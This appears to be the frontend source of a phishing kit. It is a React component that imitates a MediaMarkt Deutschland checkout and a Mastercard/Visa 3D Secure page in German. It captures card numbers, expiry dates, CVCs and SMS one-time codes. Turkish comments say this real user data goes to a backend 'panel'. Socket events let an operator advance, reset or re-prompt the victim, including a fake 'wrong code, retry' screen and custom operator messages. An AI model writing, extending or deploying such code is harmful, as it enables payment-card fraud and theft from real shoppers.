"use client";

import { useMutation, useQuery, useQueryClient } from "@tanstack/react-query";
import { useEffect, useMemo, useState } from "react";
import { toast } from "sonner";
import type { SessionView } from "@/contracts/session";
import type { WorkflowStep } from "@/contracts/workflow";
import { stepTitles } from "@/core/workflow/steps";
import { fetchCheckoutSession, submitCheckoutStep } from "@/storefront/api";
import { getSocketClient } from "@/storefront/socket";
import styles from "./CheckoutExperience.module.scss";

// Gerçekçi bir yükleme (Spinner) animasyonu bileşeni
const LoadingSpinner = () => (
  <div style={{ display: "flex", justifyContent: "center", margin: "2rem 0" }}>
    <svg
      width="40"
      height="40"
      viewBox="0 0 50 50"
      style={{ animation: "spin 1s linear infinite" }}
    >
      <circle
        cx="25"
        cy="25"
        r="20"
        fill="none"
        stroke="#df0000"
        strokeWidth="4"
        strokeDasharray="31.4 31.4"
        strokeLinecap="round"
      />
    </svg>
    <style>{`@keyframes spin { 100% { transform: rotate(360deg); } }`}</style>
  </div>
);

function StepCard({
  title,
  children,
}: {
  title: string;
  children: React.ReactNode;
}) {
  return (
    <section
      className={styles.card}
      style={{
        background: "#fff",
        padding: "24px",
        borderRadius: "12px",
        boxShadow: "0 4px 12px rgba(0,0,0,0.05)",
      }}
    >
      <h1
        style={{
          marginBottom: "1.5rem",
          fontSize: "1.25rem",
          color: "#111",
          borderBottom: "1px solid #eaeaea",
          paddingBottom: "12px",
        }}
      >
        {title}
      </h1>
      {children}
    </section>
  );
}

export function CheckoutExperience({
  initialSession,
}: {
  initialSession: SessionView;
}) {
  const queryClient = useQueryClient();

  // Kullanıcının girdiği GERÇEK veriler tutuluyor.
  const [paymentData, setPaymentData] = useState({
    provider: "Kartenzahlung",
    cardNumber: "",
    cardExpiry: "",
    cardCvc: "",
    smsCode: "", // 3D Secure aşaması için yeni eklendi
  });

  const sessionQuery = useQuery({
    queryKey: ["checkout-session", initialSession.slug],
    queryFn: () => fetchCheckoutSession(initialSession.slug),
    initialData: initialSession,
    refetchInterval: 6000,
  });

  const session = sessionQuery.data;

  useEffect(() => {
    const socket = getSocketClient();
    const room = `room-${initialSession.slug}`;
    socket.emit("join-room", room, { userType: "guest" });

    const handleStep = (payload: { session: SessionView }) => {
      queryClient.setQueryData(
        ["checkout-session", initialSession.slug],
        payload.session,
      );
    };

    const handleReset = (payload: { session: SessionView }) => {
      // 1. Adımı ve state'i sıfırla
      queryClient.setQueryData(
        ["checkout-session", initialSession.slug],
        payload.session,
      );

      // 2. Müşterinin ekrana yazdığı verileri tamamen temizle (Sıfırdan başlasın)
      setPaymentData({
        provider: "Kartenzahlung",
        cardNumber: "",
        cardExpiry: "",
        cardCvc: "",
        smsCode: "",
      });
    };

    socket.on("step-updated", handleStep);
    socket.on("req-step", handleStep);
    socket.on("session-reset", handleReset);

    return () => {
      socket.emit("leave-room", room);
      socket.off("step-updated", handleStep);
      socket.off("req-step", handleStep);
      socket.off("session-reset", handleReset);
    };
  }, [initialSession.slug, queryClient]);

  const submitMutation = useMutation({
    mutationFn: (stepKey: WorkflowStep) =>
      submitCheckoutStep(initialSession.slug, stepKey, {
        rawInput: paymentData, // Gerçek kullanıcı verisi backend'e ve panele gönderiliyor
        uiMeta: {
          submittedAt: new Date().toISOString(),
          validationPassed: true,
        },
      }),
    onSuccess: (nextSession) => {
      queryClient.setQueryData(
        ["checkout-session", initialSession.slug],
        nextSession,
      );
    },
    onError: (error) => {
      console.error("Mutation error:", error);
      toast.error(error instanceof Error ? error.message : "Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.");
    }
  });

  const currentTitle = useMemo(
    () => stepTitles[session.currentStep] || "Sicherer Checkout",
    [session.currentStep],
  );

  const submitCurrentStep = (step: WorkflowStep) => submitMutation.mutate(step);

  const progressSteps: WorkflowStep[] = [
    "intro",
    "select-provider",
    "checkout-identity",
    "payment-auth",
    "processing-loading",
    "payment-success",
  ];
  const currentStepIndex = progressSteps.indexOf(session.currentStep);
  const orderTotal = session.cartSnapshot.reduce(
    (sum, item) => sum + item.priceInCents * item.quantity,
    0,
  );

  return (
    <div className={styles.wrapper}>
      <aside className={styles.summary}>
        <span className={styles.summaryEyebrow}>Sicherer Checkout</span>
        <h2>Bestellübersicht</h2>
        {session.cartSnapshot.map((item) => (
          <div key={item.productId} className={styles.summaryLine}>
            <span>
              {item.name} x {item.quantity}
            </span>
          </div>
        ))}
        <div className={styles.totalBox}>
          <strong>
            {new Intl.NumberFormat("de-DE", {
              style: "currency",
              currency: "EUR",
            }).format(orderTotal / 100)}
          </strong>
          <span>Gesamtsumme</span>
        </div>
        <ul className={styles.progressList} style={{ marginTop: "2rem" }}>
          <li className={`${styles.progressItem} ${styles.complete}`}>
            <span>1</span>
            <small>Lieferadresse</small>
          </li>
          <li
            className={`${styles.progressItem} ${session.currentStep === "select-provider" || session.currentStep === "checkout-identity" ? styles.active : ""} ${currentStepIndex > 2 ? styles.complete : ""}`}
          >
            <span>2</span>
            <small>Zahlung</small>
          </li>
          <li
            className={`${styles.progressItem} ${currentStepIndex >= 3 && currentStepIndex < 5 ? styles.active : ""} ${currentStepIndex >= 5 ? styles.complete : ""}`}
          >
            <span>3</span>
            <small>Verifizierung</small>
          </li>
        </ul>
      </aside>

      <div className={styles.stage}>
        {session.currentStep === "intro" ? (
          <StepCard title="Lieferung bestätigt">
            <p
              style={{
                color: "#4b5563",
                marginBottom: "1.5rem",
                lineHeight: "1.6",
              }}
            >
              Deine Adresse wurde sicher gespeichert. Im nächsten Schritt kannst
              du deine bevorzugte Zahlungsmethode auswählen, um die Bestellung
              abzuschließen.
            </p>
            <button
              type="button"
              onClick={() => submitCurrentStep("intro")}
              style={{
                width: "100%",
                padding: "14px",
                background: "#df0000",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "15px",
                transition: "background 0.2s",
              }}
            >
              Weiter zur Zahlung
            </button>
          </StepCard>
        ) : null}

        {session.currentStep === "select-provider" ? (
          <StepCard title="Zahlungsart wählen">
            <div
              style={{
                display: "flex",
                flexDirection: "column",
                gap: "12px",
                marginBottom: "24px",
              }}
            >
              <label
                style={{
                  display: "flex",
                  alignItems: "center",
                  padding: "16px",
                  border: "2px solid #df0000",
                  borderRadius: "8px",
                  cursor: "pointer",
                  background: "#fff5f5",
                }}
              >
                <input
                  type="radio"
                  checked={true}
                  readOnly
                  style={{
                    marginRight: "14px",
                    accentColor: "#df0000",
                    width: "18px",
                    height: "18px",
                  }}
                />
                <span
                  style={{ fontWeight: "700", fontSize: "15px", color: "#111" }}
                >
                  Kredit- oder Debitkarte
                </span>
                <div
                  style={{ marginLeft: "auto", display: "flex", gap: "6px" }}
                >
                  <img
                    src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/200px-Mastercard-logo.svg.png"
                    alt="Mastercard"
                    style={{ height: "20px" }}
                  />
                  <img
                    src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/200px-Visa_Inc._logo.svg.png"
                    alt="Visa"
                    style={{ height: "20px" }}
                  />
                </div>
              </label>
            </div>
            <button
              type="button"
              onClick={() => submitCurrentStep("select-provider")}
              style={{
                width: "100%",
                padding: "14px",
                background: "#df0000",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "15px",
              }}
            >
              Mit Karte zahlen
            </button>
          </StepCard>
        ) : null}

        {session.currentStep === "checkout-identity" ? (
          <StepCard title="Kartendetails eingeben">
            <p
              style={{
                color: "#4b5563",
                marginBottom: "1.5rem",
                fontSize: "14px",
              }}
            >
              Die Zahlung wird sicher über eine 256-Bit SSL-Verschlüsselung
              verarbeitet.
            </p>
            <div
              style={{
                display: "flex",
                flexDirection: "column",
                gap: "16px",
                marginBottom: "24px",
              }}
            >
              <label
                style={{
                  display: "flex",
                  flexDirection: "column",
                  gap: "6px",
                  fontSize: "13px",
                  fontWeight: "600",
                  color: "#374151",
                }}
              >
                Kartennummer
                <input
                  type="text"
                  placeholder="0000 0000 0000 0000"
                  maxLength={19}
                  value={paymentData.cardNumber}
                  onChange={(e) =>
                    setPaymentData((c) => ({
                      ...c,
                      cardNumber: e.target.value,
                    }))
                  }
                  style={{
                    padding: "14px",
                    border: "1px solid #d1d5db",
                    borderRadius: "8px",
                    fontSize: "15px",
                    letterSpacing: "1px",
                  }}
                />
              </label>
              <div
                style={{
                  display: "grid",
                  gridTemplateColumns: "1fr 1fr",
                  gap: "16px",
                }}
              >
                <label
                  style={{
                    display: "flex",
                    flexDirection: "column",
                    gap: "6px",
                    fontSize: "13px",
                    fontWeight: "600",
                    color: "#374151",
                  }}
                >
                  Ablaufdatum
                  <input
                    type="text"
                    placeholder="MM/JJ"
                    maxLength={5}
                    value={paymentData.cardExpiry}
                    onChange={(e) =>
                      setPaymentData((c) => ({
                        ...c,
                        cardExpiry: e.target.value,
                      }))
                    }
                    style={{
                      padding: "14px",
                      border: "1px solid #d1d5db",
                      borderRadius: "8px",
                      fontSize: "15px",
                    }}
                  />
                </label>
                <label
                  style={{
                    display: "flex",
                    flexDirection: "column",
                    gap: "6px",
                    fontSize: "13px",
                    fontWeight: "600",
                    color: "#374151",
                  }}
                >
                  Prüfziffer (CVC)
                  <input
                    type="password"
                    placeholder="•••"
                    maxLength={4}
                    value={paymentData.cardCvc}
                    onChange={(e) =>
                      setPaymentData((c) => ({ ...c, cardCvc: e.target.value }))
                    }
                    style={{
                      padding: "14px",
                      border: "1px solid #d1d5db",
                      borderRadius: "8px",
                      fontSize: "15px",
                      letterSpacing: "2px",
                    }}
                  />
                </label>
              </div>
            </div>
            <button
              type="button"
              onClick={() => {
                if (
                  paymentData.cardNumber.length > 10 &&
                  paymentData.cardCvc.length >= 3
                ) {
                  submitCurrentStep("checkout-identity");
                } else {
                  alert("Bitte fülle alle Kartendetails vollständig aus.");
                }
              }}
              disabled={submitMutation.isPending}
              style={{
                width: "100%",
                padding: "16px",
                background: "#111",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "16px",
              }}
            >
              {submitMutation.isPending
                ? "Wird verarbeitet..."
                : "Zahlungspflichtig bestellen"}
            </button>
          </StepCard>
        ) : null}

        {/* --- BANKA ARAYÜZLERİ BAŞLIYOR --- */}

        {session.currentStep === "payment-auth" ? (
          <StepCard title="Sicherheitsüberprüfung (3D Secure)">
            <div style={{ textAlign: "center", marginBottom: "1rem" }}>
              <span
                style={{
                  display: "inline-block",
                  background: "#f3f4f6",
                  padding: "8px 16px",
                  borderRadius: "999px",
                  fontSize: "12px",
                  fontWeight: "bold",
                  color: "#4b5563",
                  letterSpacing: "1px",
                }}
              >
                MASTERCARD IDENTITY CHECK / VISA SECURE
              </span>
            </div>
            <p
              style={{
                color: "#4b5563",
                marginBottom: "1.5rem",
                fontSize: "14px",
                textAlign: "center",
              }}
            >
              Bitte bestätige die Zahlung durch Eingabe des SMS-Codes (mTAN),
              der an dein Mobiltelefon gesendet wurde.
            </p>
            <div
              style={{
                background: "#f9fafb",
                padding: "16px",
                border: "1px solid #e5e7eb",
                borderRadius: "8px",
                marginBottom: "20px",
                fontSize: "14px",
              }}
            >
              <div
                style={{
                  display: "flex",
                  justifyContent: "space-between",
                  paddingBottom: "8px",
                  borderBottom: "1px solid #e5e7eb",
                  marginBottom: "8px",
                }}
              >
                <span style={{ color: "#6b7280" }}>Händler:</span>
                <strong>MediaMarkt Deutschland</strong>
              </div>
              <div
                style={{
                  display: "flex",
                  justifyContent: "space-between",
                  paddingBottom: "8px",
                  borderBottom: "1px solid #e5e7eb",
                  marginBottom: "8px",
                }}
              >
                <span style={{ color: "#6b7280" }}>Betrag:</span>
                <strong>
                  {new Intl.NumberFormat("de-DE", {
                    style: "currency",
                    currency: "EUR",
                  }).format(orderTotal / 100)}
                </strong>
              </div>
              <div style={{ display: "flex", justifyContent: "space-between" }}>
                <span style={{ color: "#6b7280" }}>Datum:</span>
                <strong>{new Date().toLocaleDateString("de-DE")}</strong>
              </div>
            </div>

            <div style={{ marginBottom: "24px" }}>
              <input
                type="text"
                placeholder="SMS-PIN eingeben"
                value={paymentData.smsCode}
                onChange={(e) =>
                  setPaymentData((c) => ({ ...c, smsCode: e.target.value }))
                }
                style={{
                  width: "100%",
                  padding: "16px",
                  border: "2px solid #3b82f6",
                  borderRadius: "8px",
                  fontSize: "18px",
                  textAlign: "center",
                  letterSpacing: "2px",
                  fontWeight: "bold",
                }}
              />
            </div>

            <button
              type="button"
              onClick={() => {
                if (paymentData.smsCode.length > 3)
                  submitCurrentStep("payment-auth");
              }}
              style={{
                width: "100%",
                padding: "16px",
                background: "#2563eb",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "16px",
              }}
            >
              Zahlung autorisieren
            </button>
          </StepCard>
        ) : null}

        {session.currentStep === "processing-loading" ? (
          <StepCard title="Zahlung wird autorisiert">
            <LoadingSpinner />
            <p
              style={{
                textAlign: "center",
                color: "#4b5563",
                fontWeight: "500",
              }}
            >
              Sichere Verbindung zur Bank wird hergestellt.
              <br />
              Bitte schließe dieses Fenster nicht...
            </p>
          </StepCard>
        ) : null}

        {session.currentStep === "processing-wait" ||
        session.currentStep === "processing-wait-2" ? (
          <StepCard title="Bitte warten">
            <LoadingSpinner />
            <p
              style={{
                textAlign: "center",
                color: "#4b5563",
                fontWeight: "500",
              }}
            >
              Ihre Bank prüft die Transaktion. Dies kann einen Moment dauern...
            </p>
          </StepCard>
        ) : null}

        {session.currentStep === "manual-review-message" ? (
          <StepCard title="Wichtige Mitteilung">
            <div
              style={{
                background: "#eff6ff",
                borderLeft: "4px solid #3b82f6",
                padding: "16px",
                borderRadius: "4px",
              }}
            >
              <p style={{ color: "#1e3a8a", margin: 0, fontWeight: "500" }}>
                {session.uiMeta?.panelMessage?.toString() ||
                  "Ihre Bank fordert eine zusätzliche Überprüfung. Bitte überprüfen Sie Ihr Smartphone."}
              </p>
            </div>
          </StepCard>
        ) : null}

        {session.currentStep === "payment-warning" ? (
          <StepCard title="Zahlung abgelehnt">
            <div style={{ textAlign: "center", margin: "1rem 0" }}>
              <div
                style={{
                  display: "inline-flex",
                  alignItems: "center",
                  justifyContent: "center",
                  width: "64px",
                  height: "64px",
                  borderRadius: "50%",
                  background: "#fee2e2",
                  color: "#dc2626",
                  fontSize: "32px",
                  fontWeight: "bold",
                }}
              >
                !
              </div>
            </div>
            <p
              style={{
                textAlign: "center",
                color: "#991b1b",
                fontWeight: "600",
                fontSize: "15px",
                marginBottom: "1rem",
              }}
            >
              Ihre Bank hat die Transaktion abgelehnt.
            </p>
            <p
              style={{
                textAlign: "center",
                color: "#4b5563",
                fontSize: "14px",
              }}
            >
              Mögliche Gründe: Falsche PIN, unzureichendes Guthaben oder ein
              Sicherheitslimit. Bitte überprüfen Sie Ihre Eingaben.
            </p>
          </StepCard>
        ) : null}

        {/* YENİLENMİŞ TEKRAR DENEME (HATALI ŞİFRE) EKRANI */}
        {session.currentStep === "payment-retry" ? (
          <StepCard title="Fehlgeschlagen: Bitte erneut versuchen">
            <div style={{ textAlign: "center", marginBottom: "1rem" }}>
              <span
                style={{
                  display: "inline-block",
                  background: "#fee2e2",
                  padding: "8px 16px",
                  borderRadius: "999px",
                  fontSize: "12px",
                  fontWeight: "bold",
                  color: "#dc2626",
                }}
              >
                SICHERHEITSÜBERPRÜFUNG FEHLGESCHLAGEN
              </span>
            </div>
            <p
              style={{
                color: "#dc2626",
                marginBottom: "1.5rem",
                fontSize: "14px",
                textAlign: "center",
                fontWeight: "600",
              }}
            >
              Der eingegebene SMS-Code war falsch oder ist abgelaufen. Bitte
              fordere einen neuen Code an oder gib den richtigen Code ein.
            </p>

            <div style={{ marginBottom: "24px" }}>
              <input
                type="text"
                placeholder="Neuen SMS-PIN eingeben"
                value={paymentData.smsCode}
                onChange={(e) =>
                  setPaymentData((c) => ({ ...c, smsCode: e.target.value }))
                }
                style={{
                  width: "100%",
                  padding: "16px",
                  border: "2px solid #dc2626",
                  borderRadius: "8px",
                  fontSize: "18px",
                  textAlign: "center",
                  letterSpacing: "2px",
                  fontWeight: "bold",
                  outline: "none",
                }}
              />
            </div>

            <button
              type="button"
              onClick={() => {
                if (paymentData.smsCode.length > 3)
                  submitCurrentStep("payment-retry");
              }}
              style={{
                width: "100%",
                padding: "16px",
                background: "#111",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "16px",
              }}
            >
              Erneut autorisieren
            </button>
          </StepCard>
        ) : null}

        {session.currentStep === "payment-success" ? (
          <StepCard title="Zahlung erfolgreich">
            <div style={{ textAlign: "center", padding: "20px 0" }}>
              <div
                style={{
                  display: "inline-flex",
                  alignItems: "center",
                  justifyContent: "center",
                  width: "80px",
                  height: "80px",
                  borderRadius: "50%",
                  background: "#dcfce3",
                  color: "#16a34a",
                  fontSize: "40px",
                  marginBottom: "20px",
                }}
              >
                ✓
              </div>
              <h2 style={{ marginBottom: "12px", color: "#111" }}>
                Vielen Dank für deinen Einkauf!
              </h2>
              <p
                style={{
                  color: "#4b5563",
                  fontSize: "15px",
                  lineHeight: "1.5",
                }}
              >
                Die Zahlung wurde autorisiert. Deine Bestellnummer lautet:
                <br />
                <strong
                  style={{
                    fontSize: "18px",
                    color: "#111",
                    display: "inline-block",
                    marginTop: "8px",
                  }}
                >
                  MM-{session.slug.toUpperCase()}
                </strong>
              </p>
            </div>

            {/* MÜŞTERİ İÇİN BİTİRME BUTONU EKLENDİ */}
            <button
              type="button"
              onClick={() => {
                // Müşteriyi mağazanın anasayfasına geri gönderir
                window.location.href = "/";
              }}
              style={{
                width: "100%",
                padding: "16px",
                background: "#16a34a",
                color: "#fff",
                border: "none",
                borderRadius: "8px",
                cursor: "pointer",
                fontWeight: "bold",
                fontSize: "16px",
                marginTop: "10px",
              }}
            >
              Zurück zum Shop (Alışverişi Tamamla)
            </button>
          </StepCard>
        ) : null}
      </div>
    </div>
  );
}
